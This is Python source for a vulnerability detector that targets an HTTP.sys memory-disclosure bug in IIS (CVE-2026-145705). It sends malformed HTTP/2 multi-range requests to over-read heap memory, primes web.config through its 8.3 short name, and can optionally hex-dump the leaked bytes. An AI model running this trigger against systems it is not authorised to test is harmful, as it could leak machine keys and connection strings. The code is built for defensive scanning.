"""CVE-2026-145705 (IIS2BLEED) detector.

Pre-authentication memory disclosure in the Windows HTTP.sys kernel driver, fixed
by Microsoft on 2026-12-08. A malformed HTTP/2 multi-range request leaves HTTP.sys
with a stale range slot, so the response can return bytes past the end of a cached
file -- leaking adjacent heap memory, which may include a cached web.config and, in
the worst case, a hardcoded machineKey.

This is an INFORMATION-DISCLOSURE bug, not command execution: there is no RCE path
through this vector, and IIS-Sentinel does not pretend otherwise.

Safety:
  * Detection proves the bug via the tell-tale inverted byte-range signature
    (`bytes N-(N-2)/total`). By default NO leaked bytes are emitted or stored --
    only the signature and byte counts, plus booleans noting whether the leak
    *looks like* it contained config/secret markers (the values themselves are
    never printed).
  * The upstream research warns that very small over-reads can bugcheck (crash)
    an unpatched host. This detector refuses "vehicle" files smaller than
    MIN_VEHICLE bytes to stay on the safe side.
  * `leak_sample` (opt-in, operator-set) emits a bounded hexdump for evidence.

Logic adapted from the public research/PoCs: caveeroo/IIS2BLEED and
Ibonok/CVE-2026-145705-Poc.
"""
from __future__ import annotations

import re
import socket
import ssl
from typing import Any, Dict, List, Optional, Tuple

from iis_sentinel.detectors.base import Detector, Finding

try:
    import h2.config
    import h2.connection
    import h2.events
    _H2_AVAILABLE = True
except Exception:  # pragma: no cover - import guard
    _H2_AVAILABLE = False

UA = "iis-sentinel/1.0 (+authorized-scan)"
MIN_VEHICLE = 4096          # refuse smaller files (crash-safety margin)
MAX_VEHICLE = 256 * 1024
DEFAULT_SHORTNAME = "WEB~1.CON"   # 8.3 short name of web.config
_MOD = 2 ** 64

# Over-read sizes to sweep (only those < vehicle size are used).
SWEEP = (256, 512, 1024, 2048, 3072, 4096, 6144, 8192,
         10240, 12288, 16384, 24576, 32768, 65536, 131072)

# Well-known cacheable static files to use as the over-read "vehicle".
VEHICLE_CANDIDATES = (
    "/iisstart.png", "/_IISSTART.png", "/assets/logo.png", "/images/logo.png",
    "/img/logo.png", "/logo.png", "/favicon.ico", "/css/site.css",
    "/js/site.js", "/Content/logo.png",
)

# Presence-only markers: used to flag that a leak *looks* sensitive, WITHOUT
# ever printing the matched value.
_SECRET_MARKERS = {
    "configuration": rb"<configuration",
    "machineKey": rb"<machineKey",
    "validationKey": rb'validationKey\s*=\s*"[0-9A-Fa-f]{40,}',
    "connectionString": rb"connectionString\s*=",
}


class _H2NotAvailable(Exception):
    pass


class _H2Client:
    """A minimal sequential HTTP/2 client over TLS (one connection, many GETs)."""

    def __init__(self, host: str, port: int, timeout: float, insecure: bool):
        self.host = host
        self.port = port
        self.timeout = timeout
        self.insecure = insecure
        self.authority = host if port == 443 else f"{host}:{port}"
        self.tls: Optional[ssl.SSLSocket] = None
        self.conn = None

    def connect(self) -> None:
        ctx = ssl.create_default_context()
        if self.insecure:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        ctx.set_alpn_protocols(["h2"])
        raw = socket.create_connection((self.host, self.port), timeout=self.timeout)
        self.tls = ctx.wrap_socket(raw, server_hostname=self.host)
        self.tls.settimeout(self.timeout)
        if self.tls.selected_alpn_protocol() != "h2":
            raise _H2NotAvailable("endpoint did not negotiate HTTP/2")
        self.conn = h2.connection.H2Connection()
        self.conn.initiate_connection()
        self.tls.sendall(self.conn.data_to_send())

    def get(self, path: str, extra: Optional[List[Tuple[str, str]]] = None
            ) -> Tuple[int, Dict[str, str], bytes]:
        sid = self.conn.get_next_available_stream_id()
        headers = [
            (":method", "GET"),
            (":scheme", "https"),
            (":authority", self.authority),
            (":path", path),
            ("user-agent", UA),
            ("accept", "*/*"),
            ("accept-encoding", "identity"),
        ]
        if extra:
            headers += extra
        self.conn.send_headers(sid, headers, end_stream=True)
        self.tls.sendall(self.conn.data_to_send())

        resp_headers = None
        body = bytearray()
        ended = False
        while not ended:
            try:
                data = self.tls.recv(65536)
            except socket.timeout:
                break
            if not data:
                break
            for ev in self.conn.receive_data(data):
                if getattr(ev, "stream_id", None) != sid:
                    continue
                if isinstance(ev, h2.events.ResponseReceived):
                    resp_headers = ev.headers
                elif isinstance(ev, h2.events.DataReceived):
                    body += ev.data
                    self.conn.acknowledge_received_data(len(ev.data), sid)
                elif isinstance(ev, (h2.events.StreamEnded, h2.events.StreamReset)):
                    ended = True
            out = self.conn.data_to_send()
            if out:
                self.tls.sendall(out)

        hdrs: Dict[str, str] = {}
        status = -1
        for k, v in (resp_headers or []):
            key = k.decode() if isinstance(k, bytes) else k
            val = v.decode() if isinstance(v, bytes) else v
            if key == ":status":
                status = int(val)
            else:
                hdrs[key.lower()] = val
        return status, hdrs, bytes(body)

    def close(self) -> None:
        try:
            self.conn.close_connection()
            self.tls.sendall(self.conn.data_to_send())
        except Exception:
            pass
        try:
            if self.tls:
                self.tls.close()
        except Exception:
            pass


def _parse_byteranges(headers: Dict[str, str], body: bytes
                      ) -> List[Tuple[int, int, int, bytes]]:
    """Return [(start, end, total, data), ...] from a multipart/byteranges body."""
    ctype = headers.get("content-type", "")
    if "multipart/byteranges" not in ctype.lower():
        return []
    m = re.search(r"boundary=([^\s;]+)", ctype)
    if not m:
        return []
    boundary = m.group(1).strip('"')
    delim = b"--" + boundary.encode("latin-1")
    parts: List[Tuple[int, int, int, bytes]] = []
    for seg in body.split(delim):
        seg = seg.strip(b"\r\n")
        if not seg or seg == b"--":
            continue
        hdr, _, data = seg.partition(b"\r\n\r\n")
        cr = re.search(rb"(?i)content-range:\s*bytes\s+(\d+)-(\d+)/(\d+)", hdr)
        if cr:
            parts.append((int(cr.group(1)), int(cr.group(2)),
                          int(cr.group(3)), data))
    return parts


def _is_inverted(start: int, end: int) -> bool:
    """The IIS2BLEED signature: end == (start - 2) mod 2^64 (end wraps below start)."""
    return end == (start - 2) % _MOD or (end < start)


def _scan_markers(data: bytes) -> Dict[str, bool]:
    return {name: bool(re.search(pat, data)) for name, pat in _SECRET_MARKERS.items()}


class IIS2BleedDetector(Detector):
    cve = "CVE-2026-145705"
    name = "IIS2BLEED"
    severity = "HIGH"   # pre-auth memory disclosure
    DEFAULT_TARGETS: List[Tuple[str, int]] = [("https", 443)]

    def targets(self, opts: Dict[str, Any]) -> List[Tuple[str, int]]:
        override = opts.get("iis2bleed_targets")
        return list(override) if override else list(self.DEFAULT_TARGETS)

    def _pick_vehicle(self, client: _H2Client, opts: Dict[str, Any]
                      ) -> Optional[Tuple[str, int]]:
        candidates = ([opts["vehicle"]] if opts.get("vehicle")
                      else list(VEHICLE_CANDIDATES))
        for path in candidates:
            try:
                status, hdrs, body = client.get(path)
            except Exception:
                continue
            if status != 200:
                continue
            size = int(hdrs.get("content-length", len(body)) or len(body))
            if MIN_VEHICLE <= size <= MAX_VEHICLE:
                return path, size
        return None

    def check(self, host: str, scheme: str, port: int, opts: Dict[str, Any]) -> Finding:
        if scheme != "https":
            return self._skip(host, scheme, port, "IIS2BLEED only applies to HTTP/2 over TLS")
        if not _H2_AVAILABLE:
            return self._error(host, scheme, port,
                               "the 'h2' library is required (pip install h2)")

        timeout = float(opts.get("timeout", 15.0))
        insecure = bool(opts.get("insecure", False))
        shortname = opts.get("shortname", DEFAULT_SHORTNAME)
        leak_sample = int(opts.get("leak_sample", 0) or 0)

        client = _H2Client(host, port, timeout, insecure)
        try:
            client.connect()
        except _H2NotAvailable:
            return self._safe(host, scheme, port,
                              "no HTTP/2 (not reachable via this vector)")
        except OSError as exc:
            return self._error(host, scheme, port, exc)

        try:
            picked = self._pick_vehicle(client, opts)
            if not picked:
                return self._safe(host, scheme, port,
                                  "no suitable cacheable static file (vehicle) found; "
                                  "retry with --vehicle <path>")
            vehicle, size = picked

            # Range sanity check: a single range must work for the vehicle.
            try:
                st, _h, b = client.get(vehicle, [("range", "bytes=0-99")])
                range_ok = (st == 206 and len(b) == 100)
            except Exception:
                range_ok = False

            # Prime the cache: the vehicle, then web.config via its 8.3 short name.
            for _ in range(2):
                try:
                    client.get(vehicle)
                except Exception:
                    pass
            for _ in range(2):
                try:
                    client.get("/" + shortname.lstrip("/"))
                except Exception:
                    pass

            # Over-read sweep.
            for n in SWEEP:
                if n >= size:
                    continue
                rng = f"bytes={size}-,{n}-"
                try:
                    st, hdrs, body = client.get(vehicle, [("range", rng)])
                except Exception:
                    continue
                if st != 206:
                    continue
                for start, end, total, data in _parse_byteranges(hdrs, body):
                    if _is_inverted(start, end):
                        detail: Dict[str, Any] = {
                            "vehicle": vehicle,
                            "vehicle_size": size,
                            "range": rng,
                            "signature": f"bytes {start}-{end}/{total}",
                            "overread_bytes": len(data),
                            "range_sanity_ok": range_ok,
                            "leak_markers": _scan_markers(data),
                        }
                        if leak_sample > 0:
                            detail["leak_sample_hex"] = data[:leak_sample].hex()
                        return self._vuln(
                            host, scheme, port,
                            f"HTTP.sys memory disclosure confirmed "
                            f"(inverted range {start}-{end}/{total}; "
                            f"{len(data)} bytes over-read via {vehicle})",
                            **detail,
                        )

            return self._safe(host, scheme, port,
                              "no over-read signature (patched or not vulnerable)",
                              vehicle=vehicle, vehicle_size=size,
                              range_sanity_ok=range_ok)
        finally:
            client.close()
